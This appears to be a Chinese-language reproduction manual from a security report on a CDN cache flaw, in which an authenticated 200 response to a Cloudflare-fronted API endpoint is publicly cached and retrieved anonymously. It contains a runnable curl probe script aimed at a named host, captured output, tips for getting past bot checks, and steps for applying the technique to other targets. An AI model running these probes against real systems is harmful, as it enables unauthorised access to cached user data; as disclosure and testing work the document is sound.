# CDN 边缘缓存「鉴权后响应」匿名回放 —— 复现手册

## 1. 结论形态（一句话）
某接口实时回源时**一律 401（需鉴权）**，但 CDN 边缘已把一条**鉴权成功后的 200 响应**按 URL 公开缓存
（`cache-control: public, max-age=60` + `cf-cache-status: HIT`）。
未认证请求只要发出**与缓存键一致的那一个变体**，即可稳定取回该 200 响应体；
任何改变缓存键的变体立刻回源 → 401。

实测目标：`https://<HOST>`，接口 `/v1/dynamic-reward-config`（NestJS 风格错误体）。
缓存内容为公开返佣配置（321 字节），故直接机密性影响低；
但它证明**应用侧给"成功响应"统一加了 public 可缓存头**，是可放大的系统性风险。

## 2. 前置条件
- 目标可达；**必须直连**：`curl --noproxy '*'`（走代理易拿到代理页/TLS 重置 → 假阴性）。
- 无需账号、Cookie、Authorization、验证码。
- 需要知道前端站点 Origin（浏览器访问站点时 F12 → Network 里任意请求的 `Origin` 头，
  或直接 `https://<主站域名>`）。
- 建议带浏览器风格头（UA / Accept / Sec-Fetch-* / Referer），部分 CF 配置会先拦裸 curl。

## 3. 复现命令（可直接跑）

```bash
H=<API_HOST>                # 例：0xfantasy.ark.pro
P=/v1/<auth-required-path>  # 例：/v1/dynamic-reward-config
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
ORIGIN='https://<主站域名>'  # 例：https://www.ark.pro

COMMON=(-A "$UA" \
  -H 'Accept: application/json, text/plain, */*' \
  -H 'Sec-Fetch-Dest: empty' -H 'Sec-Fetch-Mode: cors' -H 'Sec-Fetch-Site: same-site' \
  -H 'Referer: https://<主站域名>/')

probe() {  # $1=描述 其余=额外头
  desc="$1"; shift
  echo "--- $desc"
  curl -sk --noproxy '*' -m 20 -D /tmp/h.$$ "${COMMON[@]}" "$@" \
       -o /tmp/b.$$ -w 'code=%{http_code} size=%{size_download}\n' "https://$H$P"
  grep -iE '^(cache-control|cf-cache-status|age|expires|vary|etag)' /tmp/h.$$
  head -c 200 /tmp/b.$$; echo
}

P="$P";            probe "1) baseline 无 Origin"
probe "2) Origin 主站"      -H "Origin: $ORIGIN"
probe "3) Origin 源码"      -H "Origin: https://$H"
probe "4) Origin: null"     -H 'Origin: null'
P="$P&cb=$RANDOM"; probe "5) Origin 主站 + 随机 query（阴性对照）" -H "Origin: $ORIGIN"
P="$P/";           probe "6) Origin 主站 + 尾部斜杠（阴性对照）"   -H "Origin: $ORIGIN"
rm -f /tmp/h.$$ /tmp/b.$$
```

## 4. 实测输出（原样，2026-11-10 / 2026-11-11 两次一致）

```
--- 1) baseline 无 Origin
code=401 size=43
vary: Accept-Encoding
cf-cache-status: BYPASS
{"message":"Unauthorized","statusCode":401}

--- 2) Origin 主站
code=200 size=321
age: 290
expires: <now+60>
cache-control: public, max-age=60
cf-cache-status: HIT
{"id":"dce46346-...","createdAt":"2025-07-30T05:58:28.547Z","smallPortionDistributionPer":"0.003",
 "minDownlineRequiredForReferralReward":1,"minUsdtRequiredForActiveUser":"100",
 "referralRewardPer":"0.1","sameLevelRewardPer":"0.1","crossLevelRewardPer":"0.05"}

--- 5) Origin 主站 + 随机 query
code=401 size=43
cf-cache-status: DYNAMIC
{"message":"Unauthorized","statusCode":401}

--- 6) Origin 主站 + 尾部斜杠
code=401 size=43
cf-cache-status: DYNAMIC
{"message":"Unauthorized","statusCode":401}
```

同批次矩阵（同一主机、同一时刻，18 个 `/v1/*` 路径 × 4 个 Origin 变体）中：
- `wallet` / `wallet-transaction` / `bonding-withdrawal` / `bond-reward-withdrawal-config` /
  `dynamic-reward-sum` / `token-price-history` / `referral-level` / `referrals*` /
  `user-temp*` / `bonding/unclaimed-nft` / `bonding/reward-history` / `bonding/disqualification`
  → 全部 `401 / 43B`（无论带不带 Origin），即**只有 dynamic-reward-config 这一条被缓存过**。
- `bond-config` → 匿名 200（该接口天生公开，不是本条洞）。
- `bonding/tvl?timeframe=1d` → 422 参数校验错。

## 5. 判据（必须三条同时成立，缺一不算）

1. **cache miss 时为 401，cache hit 时为 200**：改动 query / 尾部斜杠 / Origin 变体导致 miss 后，
   即使 Origin 完全相同也回到 401 → 证明 200 不是后端按 Origin 放行，而是缓存对象。
2. **缓存头自证**：`cf-cache-status: HIT` + `cache-control: public, max-age=60`，
   且 `age` 大于 0 并随时间增长（实测 age 从 1 → 167 → 290 递增，期间正文 md5 不变）。
3. **正文逐字节稳定**：多次命中 md5 一致（实测 `28a3f27d60b0` 前缀），
   而 miss 分支统一是 `{"message":"Unauthorized","statusCode":401}`（43B，md5 `a35da7b2f88e` 前缀）。

补充佐证：命中时还能拿到 `etag`、`accept-ranges: bytes`、`content-range`（Range 请求返回 206），
说明该 200 已被完整落成可缓存的静态对象。

## 6. 失败时的常见原因（逐条排查）

| 现象 | 原因 | 处置 |
|---|---|---|
| 全是 401 + `cf-cache-status: DYNAMIC` | 缓存已过期，当前无人带鉴权重新填充 | 等真实用户/爬虫访问后重试；或换其他路径试 |
| 全是 401 + `BYPASS` | 缺 Origin，或 CF 的 Cache Rule 对无 Origin 请求直接绕缓存 | 补 `Origin` / `Referer` |
| 拿到 403 HTML / 502 / TLS EOF | 走了本机或平台 HTTP 代理 | 加 `--noproxy '*'`；必要时 `--http1.1` |
| 403 + 挑战页 | 缺浏览器风格头，被 CF Bot Management 拦在边缘 | 补 UA / Accept / Sec-Fetch-* / Referer |
| 换了别的 Origin 就 401 | 缓存键里含 Origin（或缓存规则按 Origin 分桶） | 回到主站 Origin 再试；从浏览器 Network 里取真值 |
| 命中一次后变 401 | TTL 很短（本例 60s，但实测 age 290 仍可用） | 多次采样，记录 age 曲线 |

> 注意区分本形态与「CF 静态后缀缓存欺骗」：后者靠 `/<rand>.css` 之类后缀让边缘缓存动态页面，
> 本条**不需要改路径**，是应用主动给鉴权后响应加了 public 头导致的正常缓存被匿名复用。

## 7. 影响与放大路径（报告口径）
- 直接：本例仅泄露公开返佣配置（id 时间戳、分佣比例），**低危**。
- 放大：根因是"成功响应统一 `cache-control: public`" + "缓存键不含 Authorization"。
  若缓存规则/头覆盖到用户态路径（钱包、流水、下级关系、提现单），
  任一用户的响应会按 URL 被共享给所有匿名请求者 → 高危水平越权/数据泄露。
  **验证时只对公开/非用户态路径取证，不要用真实用户数据的缓存做展示。**
- 同时也说明 `Vary` 只有 `Accept-Encoding`，没有 `Vary: Origin` / `Vary: Authorization`。

## 8. 通用化：换目标怎么套
1. 找 CF 前置的 API 子域（响应带 `server: cloudflare` / `cf-ray`）。
2. 从前端 SPA 抓一份真实 Origin + 完整业务请求头。
3. 对一组 `/v1/*`、`/api/*` 鉴权接口跑第 3 节矩阵，**重点看 `cf-cache-status` 而不是状态码**。
4. 凡出现 `public` + `max-age` 的 200，就做一次"改 query 即 401"的阴性对照确认是缓存而不是白名单。
5. 只读、低频（每变体 1 次，间隔 ≥0.5s），不要并发轰炸。
